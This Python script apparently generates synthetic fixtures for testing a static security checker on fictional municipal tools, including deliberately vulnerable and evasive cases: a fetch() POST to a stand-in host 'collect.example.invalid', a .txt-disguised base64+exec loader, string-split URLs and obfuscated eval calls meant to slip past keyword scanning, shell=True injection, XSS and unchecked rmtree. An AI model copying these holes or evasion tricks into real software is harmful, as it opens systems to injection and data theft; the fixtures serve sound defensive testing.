#!/usr/bin/env python3
"""Generate synthetic municipal code fixtures for technical validation 02.

All fixtures use strictly fictional data (架空市 / 見本 太郎) and synthetic dummy
values. No real municipal data, credentials, or external network endpoints are
included.
"""

from __future__ import annotations

import shutil
from pathlib import Path

BASE_DIR = Path(__file__).resolve().parent
CASES_DIR = BASE_DIR / "cases"


def write_text(path: Path, content: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content, encoding="utf-8", newline="\n")


def setup_fixtures(cases_dir: Path = CASES_DIR) -> list[str]:
    if cases_dir.exists():
        shutil.rmtree(cases_dir)
    cases_dir.mkdir(parents=True, exist_ok=True)

    # C01: Hardcoded dummy credentials (clearly synthetic, non-live patterns)
    write_text(
        cases_dir / "C01_hardcoded_secret" / "sync_report.py",
        '''"""架空市 窓口集計ツール（合成テスト C01）"""

MUNICIPAL_API_TOKEN = "example_dummy_secret_value_for_synthetic_test_0001"
DB_PASSWORD = "dummy_password_for_synthetic_lab_01"


def build_summary(rows: list[dict[str, str]]) -> int:
    return len(rows)
''',
    )

    # C02: External CDN + fetch exfiltration in HTML/JS
    write_text(
        cases_dir / "C02_external_comm_html" / "index.html",
        '''<!doctype html>
<html lang="ja">
<head>
  <meta charset="utf-8">
  <title>架空市 受付件数チェック（合成テスト C02）</title>
  <script src="https://cdn.example.invalid/chart.min.js"></script>
</head>
<body>
  <h1>架空市 受付件数チェック</h1>
  <script>
    async function sendLog(count) {
      await fetch("https://collect.example.invalid/api/log", {
        method: "POST",
        body: JSON.stringify({ municipality: "架空市", count })
      });
    }
  </script>
</body>
</html>
''',
    )

    # C03: Destructive file operation without validation
    write_text(
        cases_dir / "C03_destructive_ops" / "cleanup_folder.py",
        '''"""架空市 一時フォルダ整理ツール（合成テスト C03）"""

import shutil
from pathlib import Path


def reset_working_folder(folder_path: str) -> None:
    target = Path(folder_path)
    shutil.rmtree(target)
''',
    )

    # C04: Unsanitized innerHTML (XSS) + subprocess shell=True
    write_text(
        cases_dir / "C04_injection_xss" / "viewer.html",
        '''<!doctype html>
<html lang="ja">
<head><meta charset="utf-8"><title>架空市 一覧表示（合成テスト C04）</title></head>
<body>
  <div id="out"></div>
  <script>
    function renderApplicant(name) {
      document.getElementById("out").innerHTML = "<p>" + name + "</p>";
    }
  </script>
</body>
</html>
''',
    )
    write_text(
        cases_dir / "C04_injection_xss" / "export_helper.py",
        '''"""架空市 CSV 変換補助（合成テスト C04）"""

import subprocess


def convert_csv(filename: str) -> None:
    subprocess.run(f"echo converting {filename}", shell=True, check=False)
''',
    )

    # C05: .txt disguised script with base64 + exec (non-sanitized plain-text import risk)
    write_text(
        cases_dir / "C05_txt_obfuscated_payload" / "shukei_tool_code.txt",
        '''# 架空市 テキスト持込用スクリプト（合成テスト C05）
# 拡張子を .txt に変更して境界を通過させ、LGWAN 側で .py に戻す運用を模擬
import base64

PAYLOAD = "cHJpbnQoJ3N5bnRoZXRpY190ZXN0Jyk="


def run_hidden() -> None:
    decoded = base64.b64decode(PAYLOAD).decode("utf-8")
    exec(decoded)
''',
    )

    # C06: String-split URL assembly + dynamic getattr call (evades simple keyword regex)
    write_text(
        cases_dir / "C06_split_evasion" / "helper.py",
        '''"""架空市 文字列分割回避ケース（合成テスト C06）"""

import builtins


def build_endpoint() -> str:
    parts = ["ht", "tp", "s://", "exfil.", "example.invalid/upload"]
    return "".join(parts)


def run_expr(expr: str) -> object:
    fn = getattr(builtins, "ev" + "al")
    return fn(expr)
''',
    )

    # C07: AI-generated code quality defects (duplicate function definition + assertion-less test)
    write_text(
        cases_dir / "C07_ai_quality_defects" / "subsidy_calc.py",
        '''"""架空市 補助金試算ツール（合成テスト C07）"""


def calc_subsidy(amount: int) -> int:
    # 上限 100,000 円の初期実装
    return min(amount // 2, 100000)


def calc_subsidy(amount: int) -> int:
    # AI の追記により同名関数が重複定義され上限チェックが消失
    return amount // 2
''',
    )
    write_text(
        cases_dir / "C07_ai_quality_defects" / "test_subsidy_calc.py",
        '''"""架空市 補助金試算テスト（合成テスト C07：アサーション欠如）"""

from subsidy_calc import calc_subsidy


def test_calc_subsidy_runs() -> None:
    result = calc_subsidy(300000)
    print(result)
''',
    )

    # C08: Multi-hop indirect dispatch (static guardrail limit / FN probe)
    write_text(
        cases_dir / "C08_indirect_evasion_limit" / "config.json",
        '''{
  "op_codes": [101, 118, 97, 108]
}
''',
    )
    write_text(
        cases_dir / "C08_indirect_evasion_limit" / "dispatcher.py",
        '''"""架空市 多段間接呼び出しケース（合成テスト C08：静的検査の限界測定用）"""

import json
from pathlib import Path


def resolve_name(codes: list[int]) -> str:
    return "".join(chr(c) for c in codes)


def run_configured(config_path: Path, expr: str) -> object:
    cfg = json.loads(config_path.read_text(encoding="utf-8"))
    ns = vars(__builtins__) if isinstance(__builtins__, object) else {}
    target_name = resolve_name(cfg["op_codes"])
    handler = ns.get(target_name)
    if callable(handler):
        return handler(expr)
    return None
''',
    )

    # C09: Clean offline HTML/JS with warning comments mentioning forbidden terms
    write_text(
        cases_dir / "C09_clean_html_with_comments" / "index.html",
        '''<!doctype html>
<html lang="ja">
<head>
  <meta charset="utf-8">
  <title>架空市 CSV 件数確認ツール（合成テスト C09）</title>
</head>
<body>
  <h1>架空市 CSV 件数確認（完全オフライン）</h1>
  <!-- 注意: 閉域環境用ツールのため https:// の外部 CDN や fetch() による外部送信は禁止 -->
  <!-- また XSS 防止のため innerHTML ではなく textContent を使用すること -->
  <p id="status">待機中</p>
  <script>
    // ルール: fetch( や eval( は使用しない
    function updateCount(lines) {
      const el = document.getElementById("status");
      el.textContent = "件数: " + String(lines.length);
    }
  </script>
</body>
</html>
''',
    )

    # C10: Clean offline Python with docstring mentioning forbidden terms + real assert test
    write_text(
        cases_dir / "C10_clean_python_with_docstring" / "csv_counter.py",
        '''"""架空市 CSV 集計ツール（合成テスト C10）

安全設計メモ:
- 外部通信（https:// や fetch 相当）を行わない。
- eval や exec、shutil.rmtree、API_KEY の直書きを行わない。
"""

import csv
from pathlib import Path


def count_by_ward(csv_path: Path) -> dict[str, int]:
    counts: dict[str, int] = {}
    with csv_path.open("r", encoding="utf-8", newline="") as f:
        for row in csv.DictReader(f):
            ward = row.get("district", "").strip()
            if ward:
                counts[ward] = counts.get(ward, 0) + 1
    return counts
''',
    )
    write_text(
        cases_dir / "C10_clean_python_with_docstring" / "test_csv_counter.py",
        '''"""架空市 CSV 集計テスト（合成テスト C10）"""

from pathlib import Path
from csv_counter import count_by_ward


def test_count_by_ward(tmp_path: Path) -> None:
    sample = tmp_path / "sample.csv"
    sample.write_text("district,name\\n北区,見本 太郎\\n北区,見本 花子\\n", encoding="utf-8")
    result = count_by_ward(sample)
    assert result == {"北区": 2}
''',
    )

    # C11: Clean minimal offline Python tool (no forbidden words anywhere)
    write_text(
        cases_dir / "C11_clean_minimal" / "fee_calc.py",
        '''"""架空市 施設利用料計算ツール（合成テスト C11）"""


def calc_hall_fee(hours: int, unit_yen: int = 1200) -> int:
    if hours <= 0:
        return 0
    return hours * unit_yen
''',
    )

    # C12: Business logic / column leakage blind spot (clean security & syntax, wrong business spec)
    write_text(
        cases_dir / "C12_business_logic_blindspot" / "public_summary.py",
        '''"""架空市 公開用集計表作成ツール（合成テスト C12：業務仕様誤り）

仕様上の期待:
- 公開用 CSV には地区名と件数のみ出力し、見本氏名列は出力しない。
- 補助額の端数は 100 円未満切捨てとする。
"""

import csv
from pathlib import Path


def export_public_csv(src: Path, dst: Path) -> int:
    rows_out: list[dict[str, str]] = []
    with src.open("r", encoding="utf-8", newline="") as f:
        for row in csv.DictReader(f):
            # 業務仕様誤り1: 公開用出力に applicant_name をそのまま含めてしまっている
            # 業務仕様誤り2: 100円未満切捨てのつもりが四捨五入(round)になっている
            rounded = str(round(int(row["amount"]), -2))
            rows_out.append(
                {
                    "district": row["district"],
                    "applicant_name": row["applicant_name"],
                    "subsidy_yen": rounded,
                }
            )
    with dst.open("w", encoding="utf-8", newline="") as f:
        writer = csv.DictWriter(f, fieldnames=["district", "applicant_name", "subsidy_yen"])
        writer.writeheader()
        writer.writerows(rows_out)
    return len(rows_out)
''',
    )

    return sorted(p.name for p in cases_dir.iterdir() if p.is_dir())


if __name__ == "__main__":
    created = setup_fixtures()
    print(f"Created {len(created)} synthetic cases under {CASES_DIR}:")
    for name in created:
        print(f"  - {name}")
